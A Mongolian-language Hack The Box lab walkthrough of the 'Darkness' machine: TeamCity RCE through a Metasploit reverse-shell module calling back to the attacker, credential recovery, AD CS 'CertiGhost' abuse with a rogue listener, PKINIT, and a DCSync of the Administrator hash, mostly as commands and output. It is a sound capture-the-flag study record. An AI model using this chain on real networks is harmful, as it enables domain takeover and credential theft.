# Hack The Box — Darkness

## Windows Active Directory / TeamCity / AD CS walkthrough

> **Тайлангийн төлөв:** 2026-12-15-ны лабораторийн лог дээр тулгуурлав. Administrator-ийн NTLM hash хүртэл амжилттай авсан. Харин `evil-winrm`-ээр Administrator эрхээр холбогдсон болон `root.txt`-г уншсан баталгаатай output энэ материалд хараахан байхгүй тул эцсийн алхмыг *баталгаажуулах шаардлагатай* гэж тэмдэглэв.

| Үзүүлэлт | Утга |
|---|---|
| Лаборатори | Hack The Box — Darkness |
| Target IP (энэ solve-ийн эцсийн instance) | `10.129.68.79` |
| Hostname | `DC01` |
| Domain | `DARKNESS.HTB` |
| Kali VPN IP | `10.10.14.222` (`tun0`) |
| Web stack | Microsoft IIS 10.0, TeamCity |
| TeamCity version | `2026.1.2 (build 222647)` |
| AD CS CA | `DARKNESS-CA` |
| Attacker OS/tooling | Kali Linux, Nmap, NetExec, Metasploit, Impacket, CertiGhost PoC |

**Зураг, screenshot-ийн тухай:** доорх `assets/` зурагнууд нь хэрэглэгчийн энэ ярианд оруулсан terminal output-оос сэргээн дүрсэлсэн, уншихад хялбар terminal-style нотолгоо юм. Эдгээр нь Kali desktop-оос шууд авсан raw screenshot биш. Жинхэнэ screenshot хэрэгтэй бол өөрийн Kali дээрх terminal-аас `Print Screen` эсвэл `xfce4-screenshooter` ашиглан тусад нь авч сольж болно.

---

## 1. Ажлын зорилго ба ерөнхий зам

Энэ лабораторийн зорилго нь Darkness машины эхний үйлчилгээний мэдээллийг цуглуулж, TeamCity дээрх эмзэг байдлаар анхны shell авах, дараа нь Active Directory Certificate Services (AD CS)-ийн буруу тохиргоог шалгаж домэйн контроллерийн сертификат авах замыг ашиглах байв.

Бодитоор батлагдсан довтолгооны гинжин хэлхээ:

```text
Nmap enumeration
      |
      v
IIS 10 + TeamCity 2026.1.2
      |
      v
CVE-2026-63077 TeamCity RCE
      |
      v
DARKNESS\svc_teamcity shell on DC01
      |
      v
TeamCity configuration / build credential inspection
      |
      v
l.dustiness credential (LDAP authentication verified)
      |
      v
AD CS: DARKNESS-CA + EDITF_ENABLECHASECLIENTDC + Machine template + MAQ 10
      |
      v
CVE-2026-54121 CertiGhost
      |
      v
DC01.pfx -> clock synchronization -> PKINIT
      |
      v
DC01$ NT hash + dc01.ccache
      |
      v
DCSync -> Administrator NT hash
      |
      v
[Үлдсэн баталгаажуулалт: WinRM Administrator -> root.txt]
```

Энд `svc_teamcity` нь локал service account контексттэй shell байсан; түүнийг Domain Admin эсвэл SYSTEM гэж андуурч болохгүй. Харин CertiGhost-ийн дараа `DC01$`-ийн сертификат, Kerberos credential болон hash авах шат амжилттай болсон.

## 2. Reconnaissance ба target-ийг зөв тогтоох

### 2.1 IP болон `/etc/hosts`

HTB instance restart хийхэд IP өөрчлөгдсөн. Энэ write-up-д эцсийн ашигласан IP нь `10.129.68.79`. Өмнө харагдсан `.77` болон хуучин instance-ийн бусад IP-г энэ командуудад бүү ашигла.

```bash
sudo sed -i -E '/(^|[[:space:]])(darkness\.htb|dc01\.darkness\.htb|devops-portal\.darkness\.htb)([[:space:]]|$)/Id' /etc/hosts

echo "10.129.68.79 dc01.darkness.htb darkness.htb devops-portal.darkness.htb" | sudo tee -a /etc/hosts

getent hosts darkness.htb
getent hosts dc01.darkness.htb
getent hosts devops-portal.darkness.htb
```

`sed` дээрх `/I` нь том/жижиг үсгийг ялгахгүй хайдаг. Өмнө нь `Darkness.htb` гэж том үсгээр үлдсэн мөр байсан тул case-insensitive байдлаар цэвэрлэх нь давхар IP mapping үлдэхээс сэргийлнэ.

VPN интерфейс:

```bash
ip -4 addr show tun0
```

Энэ solve-ийн үеэр `tun0` дээр `10.10.14.222/23` байсан.

### 2.2 Эхний service scan

Эхлээд Windows AD орчны түгээмэл портуудыг шалгасан:

```bash
nmap -Pn -p 80,88,135,139,389,445,5985,636,3268 10.129.68.79
```

Дараа нь service/version болон default NSE скрипт ажиллуулсан:

```bash
nmap -Pn -sC -sV -p 80,88,135,139,389,445,5985,636,3268 \
  10.129.68.79 -oN darkness-enum.txt
```

Бүрэн TCP port scan:

```bash
sudo nmap -Pn -n -p- -T4 --min-rate 1000 \
  10.129.68.79 -oN darkness-allports.txt
```

<figure>
<img src="assets/01-full-port-scan.png" alt="Бүрэн TCP port scan-ийн сэргээн дүрсэлсэн terminal output" width="100%">
<figcaption>Зураг 1. Nmap full TCP scan — log-оос сэргээн дүрсэлсэн.</figcaption>
</figure>

Бүрэн scan-аар дараах портууд нээлттэй байсан:

| Порт | Үйлчилгээ | Ажиглалт |
|---:|---|---|
| 53 | DNS | Домэйн нэрийн үйлчилгээ |
| 80 | HTTP | Microsoft IIS 10.0; TeamCity virtual host мөн энд байрлаж байсан |
| 88 | Kerberos | Active Directory authentication |
| 135 | MSRPC | Windows RPC endpoint mapper |
| 139 | NetBIOS-SSN | Windows file/network service |
| 389 | LDAP | Active Directory LDAP |
| 445 | SMB | SMB signing enabled and required |
| 464 | kpasswd5 | Kerberos password change |
| 593 | RPC over HTTP | RPC endpoint mapping |
| 636 | LDAPS | TLS-аар LDAP |
| 3268 | Global Catalog | AD Global Catalog |
| 3269 | Global Catalog SSL | TLS Global Catalog |
| 5985 | WinRM | HTTP management endpoint |
| 9389 | AD Web Services | Active Directory Web Services |
| 49664, 49667, 49676, 49677, 49681, 49723, 49729, 49752 | Dynamic RPC | Windows dynamic RPC ports |

Энэ scan-д `1433/tcp` нээлттэй гараагүй. Тиймээс өөр нэг Darkness нэртэй write-up-д дурдсан MSSQL linked-server замыг энэ target дээр шууд хэрэглэх үндэс байгаагүй. `-p-` scan нь бүх TCP портыг хамарсан тул MSSQL `1433` нээлттэй биш гэдгийг илүү итгэлтэйгээр ялгаж чадсан.

Nmap service detection дээр `Domain: DARKNESS.HTB`, `Host: DC01`, `Microsoft Windows Kerberos`, `Microsoft Windows Active Directory LDAP` гэж илэрсэн. SMB signing enabled and required байв.

### 2.3 Anonymous SMB ба LDAP RootDSE

Anonymous SMB шалгалт:

```bash
smbclient -N -L //10.129.68.79/
```

Anonymous login болсон ч share жагсаалт хоосон байсан; SMB1 workgroup listing дээр `NT_STATUS_RESOURCE_NAME_NOT_FOUND` гарсан. Энэ нь anonymous user-д ашигтай share нээлттэй байгааг харуулаагүй.

LDAP RootDSE:

```bash
ldapsearch -x -H ldap://10.129.68.79 \
  -s base -b "" defaultNamingContext namingContexts dnsHostName
```

Гол үр дүн:

```text
dnsHostName: DC01.DARKNESS.HTB
defaultNamingContext: DC=DARKNESS,DC=HTB
namingContexts: CN=Configuration,DC=DARKNESS,DC=HTB
namingContexts: CN=Schema,CN=Configuration,DC=DARKNESS,DC=HTB
namingContexts: DC=DomainDnsZones,DC=DARKNESS,DC=HTB
namingContexts: DC=ForestDnsZones,DC=DARKNESS,DC=HTB
```

Эндээс DNS domain болон AD naming context-ийг баталгаажуулсан.

---

## 3. TeamCity discovery ба анхны shell

### 3.1 Virtual host-ийг шалгах

Үндсэн сайт `darkness.htb` нь Darkness Security-ийн нүүр хуудас буцаасан. Харин `devops-portal.darkness.htb` руу очиход TeamCity login endpoint илэрсэн.

```bash
curl -i http://darkness.htb/

curl -i --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/
```

TeamCity login хуудасны version:

```bash
curl -sS --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/login.html \
  | grep -iE 'version|build|teamcity|2026'
```

Үр дүн: **TeamCity `2026.1.2 (build 222647)`**.

REST server endpoint-д authentication шаардаж `401` буцаасан:

```bash
curl -sS -i --resolve devops-portal.darkness.htb:80:10.129.68.79 \
  http://devops-portal.darkness.htb/app/rest/server
```

`401 Authentication required` нь REST API authentication шаардаж байгааг илтгэсэн. Харин login page дээрх version string-ээс TeamCity-ийн хувилбарыг тогтоосон.

<figure>
<img src="assets/02-teamcity-version.png" alt="TeamCity хувилбар ба Metasploit module-ийн terminal output" width="100%">
<figcaption>Зураг 2. TeamCity 2026.1.2 болон Metasploit module-ийн хайлтын үр дүн.</figcaption>
</figure>

### 3.2 CVE-2026-63077 module

Metasploit дээр module хайсан:

```text
msfconsole -q
search cve:2026-63077
```

Илэрсэн module:

```text
exploit/multi/http/jetbrains_teamcity_rce_cve_2026_63077
```

Энэ CVE-ийн хувьд JetBrains-ийн advisory-д TeamCity agent polling protocol-оор authentication шаардахгүйгээр server process-ийн эрхээр command execution хийх боломжтой гэж тайлбарласан. JetBrains-ийн мэдээллээр засварлагдсан хувилбарууд нь `2025.11.7` болон `2026.1.3`; энэ лабораторид илэрсэн `2026.1.2` нь `2026.1.3`-аас өмнөх хувилбар байв.

Metasploit-ийн тохиргоо (энэ instance-ийн утгууд):

```text
use exploit/multi/http/jetbrains_teamcity_rce_cve_2026_63077
set RHOSTS 10.129.68.79
set RPORT 80
set VHOST devops-portal.darkness.htb
set TARGET 0
set PAYLOAD java/jsp_shell_reverse_tcp
set LHOST 10.10.14.222
set LPORT 4444
show options
check
run
```

`TARGET 0` нь Java Server Page target. `LHOST` нь Kali-ийн `tun0` IP. `VHOST` заах нь IIS reverse proxy-ийн ард зөв TeamCity virtual host руу хүсэлт очиход чухал байсан.

Энэ алхмын дараа Windows CMD reverse shell авсан. Shell дээр дараах байдлаар өөрийгөө таньсан:

```cmd
whoami
hostname
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

Гол үр дүн:

```text
darkness\svc_teamcity
DC01
OS Name: Microsoft Windows Server 2025 Datacenter
OS Version: 10.0.26100 N/A Build 26100
```

<figure>
<img src="assets/03-foothold-shell.png" alt="svc_teamcity shell identity-ийн terminal output" width="100%">
<figcaption>Зураг 3. TeamCity RCE-ийн дараах shell identity.</figcaption>
</figure>

**Анхаарах нь:** `svc_teamcity` нь анхны foothold. Энэ шатанд хэрэглэгчийг Administrator, SYSTEM эсвэл Domain Admin болсон гэж үзээгүй.

---

## 4. TeamCity credential-ээс домэйн хэрэглэгч рүү

TeamCity-ийн build configuration, project параметрүүдийг шалгах явцад `PlatformEngineering` project болон хэд хэдэн build type илэрсэн. Engineering build-ийн параметрүүдэд `env.DEPLOY_CREDS` нэртэй deployment credential байгааг өмнөх enumeration дээр тогтоосон.

TeamCity configuration-д password ихэвчлэн хамгаалсан (`secure:`) утгаар хадгалагддаг. Хадгалсан утгыг тайлж унших явцын эцэст дараах decrypted output гарсан:

```text
Decrypted bytes: b'<REDACTED>\x04\x04\x04\x04'
```

Сүүлийн дөрвөн byte нь PKCS#7 padding байсан тул password-ийн plaintext-ийг padding-гүйгээр салгаж авсан. **Тайланд нууц үг, шифрлэсэн payload, private key болон хэшийн утгыг зориуд нуусан.** Эдгээрийг зөвхөн өөрийн HTB lab дээрх local terminal-д ашиглах нь зөв.

Энэ тайлангийн хадгалагдсан логт TeamCity encryption key-г хэрхэн гаргасан болон cipher object-ийг хэрхэн байгуулсан эх код бүрэн үлдээгүй. Тиймээс дутуу хэсгийг таамгаар нөхөж код зохиогоогүй; зөвхөн баталгаажсан үр дүн, дараагийн authentication шалгалтыг оруулав.

Zsh дээр нууц үгийг history болон terminal output-д ил гаргахгүйгээр хувьсагчид унших:

```zsh
read -r -s "PASS?l.dustiness password: "
```

Дараа нь credential-ийг LDAP-аар шалгасан:

```bash
nxc ldap 10.129.68.79 -d DARKNESS -u l.dustiness -p "$PASS"
```

Үр дүн:

```text
[+] DARKNESS\l.dustiness:[REDACTED]
```

Ингэснээр TeamCity-ээс олсон credential нь шинэ `10.129.68.79` instance дээр LDAP authentication-д хүчинтэйг баталсан.

**Shell-ийн сануулга:** `read -rs PASS` нь Bash-ийн бичлэг; энэ орчин Zsh байсан тул `read -r -s "PASS?prompt"` ашигласан. Шинэ Terminal нээхэд shell variable дахин хоосон байж болох тул `$PASS`-ийг ашиглахаасаа өмнө шалгах хэрэгтэй.

---

## 5. AD CS / CertiGhost-д шаардлагатай нөхцөлүүдийг шалгах

Foothold-оос хойш Windows Server 2025 дээр AD CS ажиллаж байгаа эсэх, CA тохиргоо болон certificate template-ийн шаардлагуудыг шалгасан.

### 5.1 CA configuration

Windows shell дээр:

```cmd
certutil -getreg policy\EditFlags
certutil -getreg CA\CAType
reg query "HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration" /s /v EditFlags
```

Баталгаажсан үр дүн:

```text
EditFlags REG_DWORD = 11014e
EDITF_ENABLECHASECLIENTDC -- 100000 (1048576)

CAType REG_DWORD = 0
ENUM_ENTERPRISE_ROOTCA -- 0
```

`0x11014e` дотор `0x00100000` буюу `EDITF_ENABLECHASECLIENTDC` flag идэвхтэй байсан. `CAType = 0` нь Enterprise Root CA гэсэн утгатай.

CA-ийн AD бүртгэл болон нийтлэгдсэн template-үүд:

```cmd
certutil -ADCA
```

Үр дүнгээс:

```text
cn = DARKNESS-CA
dNSHostName = DC01.DARKNESS.HTB
certificateTemplates = ... Machine ...
```

`certutil -CATemplates -config "DC01\DARKNESS-CA"` ажиллуулахад `Access is denied` гарсан. Энэ нь тухайн shell-ийн permission хүрэхгүй байгааг илэрхийлсэн; template байхгүй гэсэн үг биш. Харин `certutil -dsTemplate Machine`-ээр AD дахь Machine template-ийн properties-г уншиж чадсан.

### 5.2 Machine template ба MachineAccountQuota

```cmd
certutil -dsTemplate Machine
```

Чухал талбарууд:

```text
cn = "Machine"
msPKI-Enrollment-Flag = "32"
msPKI-Certificate-Name-Flag = "402653184"
```

`402653184` decimal нь `0x18000000` hex-тэй тэнцэнэ. PoC-ийн шалгах нөхцөлд DNS name-тэй холбоотой template flag шаардлагатай байдаг; энэ template-ийн flag шаардлагатай битүүдтэй давхцаж байсан.

MachineAccountQuota:

```cmd
powershell -NoProfile -Command "$d = [ADSI]'LDAP://DC=DARKNESS,DC=HTB'; $d.Properties['ms-DS-MachineAccountQuota'].Value"
```

Үр дүн: `10`.

Эдгээр нөхцөл нийлээд CertiGhost-ийн precondition хангаж байгаа эсэхийг илүү итгэлтэй шалгах боломж өгсөн:

| Шаардлага | Лабораторийн үр дүн |
|---|---|
| Enterprise CA | `DARKNESS-CA`, Enterprise Root CA |
| Chase flag | `EDITF_ENABLECHASECLIENTDC` enabled |
| OS build | Windows Server 2025 build `26100.32995` |
| Machine template | CA дээр нийтлэгдсэн |
| Machine template name flag | `0x18000000` |
| MachineAccountQuota | `10` |
| Low-privileged domain account | `l.dustiness` LDAP authentication амжилттай |
| Callback IP | Kali `tun0` — `10.10.14.222` |
| Callback ports | TCP 389 болон 445 сул байсан |

<figure>
<img src="assets/04-adcs-enumeration.png" alt="AD CS CA and Machine template enumeration" width="100%">
<figcaption>Зураг 4. Enterprise CA, chase flag, Machine template болон quota-ийн шалгалт.</figcaption>
</figure>

### 5.3 CertiGhost-ийн товч тайлбар

CertiGhost (`CVE-2026-54121`) нь AD CS Enterprise CA-ийн certificate-enrollment chase fallback-ийн authorization алдааг ашигладаг. Эмзэг CA нь enrollment request-д заасан `cdc` endpoint рүү очиж LDAP/SMB талаас client/domain controller-ийн мэдээлэл авах chase урсгал үүсгэдэг. Хэрэв шаардлагатай орчны нөхцөлүүд хангагдсан бол буруу endpoint-д итгэж, Domain Controller-ийн identity-тэй сертификат гаргах эрсдэлтэй.

Microsoft-ийн тайлбарт Enterprise CA, DNS name шаарддаг template, domain user-ийн хүчинтэй эрх, MachineAccountQuota эсвэл хянадаг computer account, мөн CA-аас attacker-ийн SMB/LDAP listener рүү сүлжээний хүрэх боломж зэрэг нөхцөлүүдийг дурдсан. Microsoft-ийн Windows Server 2025 засварын build нь `26100.33158`; энэ лабораторид харагдсан `26100.32995` түүнээс доогуур байсан.

---

## 6. CertiGhost PoC-г бэлтгэж ажиллуулах

### 6.1 Repository ба Python virtual environment

```bash
cd ~/Downloads

git clone https://github.com/aniqfakhrul/CVE-2026-54121.git
cd CVE-2026-54121

python3 -m venv .venv
source .venv/bin/activate

python -m pip install --upgrade pip

python -m pip install \
  git+https://github.com/fortra/impacket.git \
  cryptography pyasn1 asn1crypto pycryptodome dnspython
```

PoC-ийн CLI-ийг шалгасан:

```bash
python certighost.py --help
```

Эндээс `-d`, `-u`, `-p`, `--dc-ip`, `--ca-ip`, `--ca`, `--listener`, `--target-san`, `--template` сонголтуудыг харсан.

### 6.2 Listener port чөлөөтэй эсэх

```bash
sudo ss -lntp | grep -E ':(389|445)\b' || echo "389 and 445 are free"
```

Үр дүн: `389 and 445 are free`.

`tun0` болон route:

```bash
ip -4 addr show tun0
ip route get 10.129.68.79
```

Үр дүнгээс source IP `10.10.14.222`, interface `tun0` байсныг баталсан.

### 6.3 PoC ажиллуулах

Password-ийг shell history-д үлдээхгүй байхын тулд `getpass` ашигласан. Энэ нь PoC-ийн CLI arguments-д password-ийг runtime үед дамжуулна.

```bash
sudo .venv/bin/python -c '
import getpass, runpy, sys

password = getpass.getpass("DARKNESS\\l.dustiness password: ")

sys.argv = [
    "certighost.py",
    "-d", "DARKNESS.HTB",
    "-u", "l.dustiness",
    "-p", password,
    "--dc-ip", "10.129.68.79",
    "--ca-ip", "10.129.68.79",
    "--ca", "DARKNESS-CA",
    "--listener", "10.10.14.222",
    "--target-san", "DC01$",
    "--template", "Machine",
    "--debug"
]

runpy.run_path("certighost.py", run_name="__main__")
'
```

Параметрийн утгуудын тайлбар:

- `-d DARKNESS.HTB` — AD DNS domain.
- `-u l.dustiness` — баталгаажсан domain user.
- `--dc-ip 10.129.68.79` — Domain Controller.
- `--ca-ip 10.129.68.79`, `--ca DARKNESS-CA` — CA мөн DC дээр байрлаж байгааг заасан.
- `--listener 10.10.14.222` — Kali-ийн VPN IP; CA callback энэ IP рүү ирнэ.
- `--target-san DC01$` — зорилтот computer account.
- `--template Machine` — нийтлэгдсэн Machine certificate template.
- `--debug` — протоколын үе шатыг оношлох дэлгэрэнгүй output.

### 6.4 Эхний ажиллуулалтын үр дүн

PoC-ийн эхний LDAPS computer creation оролдлого `WILL_NOT_PERFORM` / `ERROR_BAD_NETPATH` төрлийн алдаа өгсөн. Гэхдээ PoC SAMR fallback ашиглаад computer account үүсгэж чадсан:

```text
[*] Creating computer: GHOSTXPFLSUHT$
[DEBUG] Computer creation: falling back to SAMR
[DEBUG] Computer creation: SAMR succeeded
```

Үүний дараа rogue SMB/LDAP listener-үүд эхэлсэн. Netlogon authentication амжилттай болж, CA RPC request нь `CR_DISP_ISSUED` төлөвөөр буцаж, `dc01.pfx` файл хадгалагдсан:

```text
[*] Starting rogue servers (LSA:445 + LDAP:389)
[*] Requesting certificate (template=Machine, cdc=10.10.14.222)
[DEBUG] Netlogon: secure channel established
[DEBUG] CA RPC: request_id=11, disposition=3 (CR_DISP_ISSUED)
    Saved: dc01.pfx
```

PoC-ийн дараагийн PKINIT шатанд `KRB_AP_ERR_SKEW (Clock skew too great)` алдаа гарсан. Энэ алдаа нь сертификат олгогдоогүй гэсэн үг биш — дээрх мөрөөр `dc01.pfx` хадгалагдсан нь батлагдсан. Цагийн зөрүүг засаж PKINIT-ийг тусад нь дахин хийсэн.

<figure>
<img src="assets/05-certighost-chain.png" alt="CertiGhost certificate issuance result and clock skew error" width="100%">
<figcaption>Зураг 5. CertiGhost-ийн CA request амжилттай гарсан, PKINIT цагийн зөрүүнээс болж зогссон.</figcaption>
</figure>

---

## 7. Kerberos clock skew засах ба сертификатыг дахин ашиглах

### 7.1 Цагийн зөрүүг илрүүлэх

Эхний Nmap scan дээр `clock-skew` ойролцоогоор 8 цаг гэж гарсан. `ntpdate -q` үүнийг яг хэмжсэн:

```bash
date -u
sudo ntpdate -q 10.129.68.79
```

Хүлээн авсан offset ойролцоогоор `+28694` секунд буюу 7 цаг 58 минут байсан. Kerberos-ийн timestamp шалгалтанд энэ зөрүү нөлөөлж `KRB_AP_ERR_SKEW` үүсгэсэн.

### 7.2 Kali-ийн цагийг DC-ээс тааруулах

```bash
sudo timedatectl set-ntp false
sudo ntpdate -u 10.129.68.79
date -u
```

`ntpdate` дараах байдлаар цагийг зассан:

```text
CLOCK: time stepped by 28694.098469
```

> Энэ нь Kali-ийн системийн цагийг өөрчилдөг. Лаборатори дууссаны дараа шаардлагатай бол өөрийн хэвийн NTP тохиргоог дахин идэвхжүүл.

### 7.3 Хадгалсан PFX-ээс PKINIT хийх

Шинэ CertiGhost exploit ажиллуулахын оронд өмнө нь үүссэн `dc01.pfx`-ийг дахин ашигласан. Файлын байгааг шалгасан:

```bash
ls -lh dc01.pfx
```

Дараа нь PoC module-ийн `pkinit_and_hash()` функцийг дуудаж PKINIT хэсгийг тусад нь ажиллуулсан:

```bash
python - <<'PY'
from pathlib import Path
import certighost

pfx = Path("dc01.pfx")
if not pfx.is_file():
    raise SystemExit("dc01.pfx not found")

certighost.DEBUG = True

nt_h, lm_h, ccname = certighost.pkinit_and_hash(
    pfx.read_bytes(),
    "dc01$",
    "DARKNESS.HTB",
    "10.129.68.79"
)

print("NT hash:", "[REDACTED]")
print("LM hash:", lm_h)
print("CCache:", ccname)
PY
```

Бодит ажиллуулалтын үр дүн:

```text
NT hash: [REDACTED]
LM hash: aad3b435b51404eeaad3b435b51404ee
CCache: dc01.ccache
```

Энэ шат амжилттай болсноор `DC01$` computer account-ийн Kerberos credential болон NT hash гарсан.

<figure>
<img src="assets/06-time-sync-pkinit.png" alt="NTP synchronization and PKINIT result" width="100%">
<figcaption>Зураг 6. DC цагтай тааруулсны дараа өмнө авсан PFX-ээр PKINIT амжилттай болсон.</figcaption>
</figure>

**Файлын хамгаалалт:** `dc01.pfx` нь private key агуулдаг. Үүнийг нийтэд хуваалцахгүй, report эсвэл GitHub repository-д хавсаргахгүй. Лабораторийн дараа файлд хандах эрхийг хязгаарлах эсвэл хэрэггүй болсон бол аюулгүй устгах хэрэгтэй.

---

## 8. DC01$ hash баталгаажуулалт ба DCSync

### 8.1 NetExec-аар DC01$ authentication шалгах

```bash
nxc smb 10.129.68.79 -d DARKNESS -u 'DC01$' -H '<DC01_NT_HASH>'
```

Бодит output дээр:

```text
[+] DARKNESS\DC01$:[HASH REDACTED]
```

Ингэснээр PKINIT-ээс гарсан NT hash нь SMB authentication-д хүчинтэйг шалгасан.

### 8.2 Administrator-ийн credential-ийг DCSync хийх

`impacket-secretsdump`-ийг эхлээд `.venv/bin` дотроос хайсан ч тэнд executable байсангүй. `command -v`-ээр Kali-ийн системийн executable `/usr/bin/impacket-secretsdump` байгааг олж, тэр командыг ашигласан.

```bash
impacket-secretsdump \
  -just-dc-user Administrator \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:<DC01_NT_HASH>' \
  'DARKNESS.HTB/DC01$@10.129.68.79'
```

Үр дүнгээс:

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:LM_HASH:[ADMIN_NT_HASH REDACTED]:::
[*] Kerberos keys grabbed
[*] Cleaning up...
```

`RID 500` нь Administrator account-ийг зааж байгаа. Эндээс Administrator-ийн NTLM hash гарсан. Энэ нь DCSync ажиллагаа амжилттай болсныг илтгэнэ.

<figure>
<img src="assets/07-dcsync-admin.png" alt="DC01$ authentication and Administrator DCSync output" width="100%">
<figcaption>Зураг 7. DC01$ SMB authentication болон Administrator-ийн DCSync үр дүн.</figcaption>
</figure>

---

## 9. Үлдсэн алхам — Administrator WinRM ба root.txt

Одоогийн өгөгдсөн terminal log Administrator-ийн hash гарсан дээр дууссан. Иймээс WinRM access болон `root.txt`-ийн утгыг баталгаатай болсон гэж тайланд бичээгүй. Дараахыг өөрийн Kali дээр гүйцэтгэж эцсийн нотолгоог нэмнэ.

Administrator NT hash-ийг prompt-оор нууцаар оруул:

```zsh
read -r -s "ADMIN_NT?Administrator NT hash: "
```

WinRM authentication:

```bash
nxc winrm 10.129.68.79 -d DARKNESS -u Administrator -H "$ADMIN_NT"
```

Хэрэв амжилттай бол Evil-WinRM shell нээ:

```bash
evil-winrm -i 10.129.68.79 -u Administrator -H "$ADMIN_NT"
```

Shell дотор identity болон flag-ийн байршлыг шалга:

```powershell
whoami
Get-Content C:\Users\Administrator\Desktop\root.txt
```

`whoami` дээр `darkness\administrator` эсвэл адилтгах domain Administrator identity гарч, `root.txt`-ийн flag харагдвал тайлангийн төгсгөлийг баталгаажуулж болно. Flag-ийн бодит утгыг өөрийн тайланд шаардлагатай бол нэмж оруул; олон нийтэд нийтлэх хувилбарт flag болон credential-ийг redacted байлгахыг зөвлөж байна.

---

## 10. Энэ solve-ийн үеэр гарсан алдаа ба шийдэл

| Асуудал | Яагаад болсон | Шийдэл |
|---|---|---|
| `10.129.68.77` руу scan хийхэд бүх порт filtered | `/etc/hosts` дээр `.79` бичсэн мөртэйгээ `.77` scan хийсэн | Одоогийн target IP-г нэг мөрөөр баталгаажуулж `.79` дээр scan хийсэн |
| `/etc/hosts` дээр хуучин IP үлдсэн | `Darkness.htb` том үсгээр байсан тул case-sensitive `sed` устгаагүй | `sed`-ийн `/I` flag-аар case-insensitive арилгасан |
| MSSQL write-up таарахгүй | Тэр write-up `darkzero.htb`, `john.w`, `DC02`, MSSQL 1433 тухай байсан; энэ target `DARKNESS.HTB`, `DC01`, TeamCity байсан | Full TCP scan хийж `1433` нээлттэй биш гэдгийг баталсан |
| `read -rs PASS` дээр `read: -p: no coprocess` | Zsh ба Bash-ийн `read` синтакс ялгаатай | Zsh-д `read -r -s "PASS?prompt"` ашигласан |
| `PASS is empty` | Password хувьсагч хоосон байсан | Password-ийг prompt-оор дахин уншаад `[[ -n "$PASS" ]]` шалгасан |
| SMB дээр NetBIOS timeout | Тухайн SMB шалгалтын холболт хугацаа хэтэрсэн; credential баталгаажаагүй | `nxc ldap` ашиглаж credential-ийг LDAP-аар тусад нь баталсан |
| CertiGhost эхний LDAPS computer creation алдаа | PoC-ийн LDAPS add request `WILL_NOT_PERFORM` буцаасан | PoC SAMR fallback ашиглан computer account үүсгэсэн |
| PKINIT дээр `KRB_AP_ERR_SKEW` | Kali ба DC01 цаг ~7 цаг 58 минут зөрсөн | `ntpdate -q`, дараа нь `timedatectl set-ntp false` ба `ntpdate -u` ашигласан; PFX-ийг дахин ашигласан |
| `./.venv/bin/impacket-secretsdump` олдоогүй | Impacket executable system-wide `/usr/bin` дээр суусан | `command -v impacket-secretsdump` хийгээд system executable-г ажиллуулсан |
| Terminal дээр command echo давхардаж харагдсан | Reverse shell-ийн input/output echo болон buffer-ийн асуудал байж болох; тухайн үед тусдаа халдлага болсон нотолгоо байгаагүй | Session-ийг зогсоож Kali-ийн `pgrep`, `ss`, `who`, `w`, shell history-ийг шалгасан; энэ тайланд үүнийг гаднын хүн оролцсон гэж дүгнээгүй |

---

## 11. Ашигласан үндсэн командуудын нэгтгэл

```bash
# Host mapping
sudo sed -i -E '/(^|[[:space:]])(darkness\.htb|dc01\.darkness\.htb|devops-portal\.darkness\.htb)([[:space:]]|$)/Id' /etc/hosts
echo "10.129.68.79 dc01.darkness.htb darkness.htb devops-portal.darkness.htb" | sudo tee -a /etc/hosts

# Recon
nmap -Pn -sC -sV -p 80,88,135,139,389,445,5985,636,3268 10.129.68.79 -oN darkness-enum.txt
sudo nmap -Pn -n -p- -T4 --min-rate 1000 10.129.68.79 -oN darkness-allports.txt

# TeamCity discovery
curl -sS --resolve devops-portal.darkness.htb:80:10.129.68.79 http://devops-portal.darkness.htb/login.html | grep -iE 'version|build|teamcity|2026'

# Domain credential verification
nxc ldap 10.129.68.79 -d DARKNESS -u l.dustiness -p "$PASS"

# AD CS checks (inside Windows shell)
certutil -getreg policy\EditFlags
certutil -getreg CA\CAType
certutil -ADCA
certutil -dsTemplate Machine

# CertiGhost PKINIT time sync
sudo ntpdate -q 10.129.68.79
sudo timedatectl set-ntp false
sudo ntpdate -u 10.129.68.79

# DC01$ validation and Administrator DCSync
nxc smb 10.129.68.79 -d DARKNESS -u 'DC01$' -H '<DC01_NT_HASH>'
impacket-secretsdump -just-dc-user Administrator -hashes 'aad3b435b51404eeaad3b435b51404ee:<DC01_NT_HASH>' 'DARKNESS.HTB/DC01$@10.129.68.79'
```

---

## 12. Дүгнэлт

Энэ лабораторийн хамгийн чухал зүйл нь зөвхөн exploit ажиллуулах биш, харин нэг шатны үр дүнг дараагийн шатны нөхцөлтэй холбож шалгах явдал байлаа. Эхний scan-аар DC01-ийн AD service-үүд болон IIS илэрсэн. TeamCity version шалгалтаар `2026.1.2` байгааг тогтоож, `CVE-2026-63077` module-оор `svc_teamcity` shell авсан. Дараа нь TeamCity-ийн configuration-аас олдсон credential-ийг LDAP-аар баталгаажуулсан.

Privilege escalation хэсэгт AD CS-ийн Enterprise CA, `EDITF_ENABLECHASECLIENTDC`, Machine template, MachineAccountQuota зэрэг нөхцөлийг шалгасан. CertiGhost PoC-ийн эхний ажиллуулалтаар сертификат гарсан боловч цагийн зөрүүнээс PKINIT унасан. Kali-ийн цагийг DC-тэй тааруулж, өмнө хадгалсан `dc01.pfx`-ээр PKINIT-г дахин хийхэд `dc01.ccache` болон `DC01$` hash гарсан. Тэр hash-аар SMB authentication шалгаж, Impacket `secretsdump` ашиглан Administrator-ийн hash-ийг DCSync хийж авсан.

Ингэснээр энэ логийн хамгийн сүүлийн батлагдсан цэг нь **Administrator NTLM hash авсан** явдал юм. `evil-winrm` болон `root.txt`-ийн output нэмэгдсэний дараа л “машиныг бүрэн дуусгасан” гэж эцэслэн баталгаажуулна.

---

## 13. Ашигласан эх сурвалж

1. [JetBrains — CVE-2026-63077 advisory](https://blog.jetbrains.com/teamcity/2026/07/cve-2026-63077/) — TeamCity agent polling protocol-ийн unauthenticated RCE, засварлагдсан хувилбарууд.
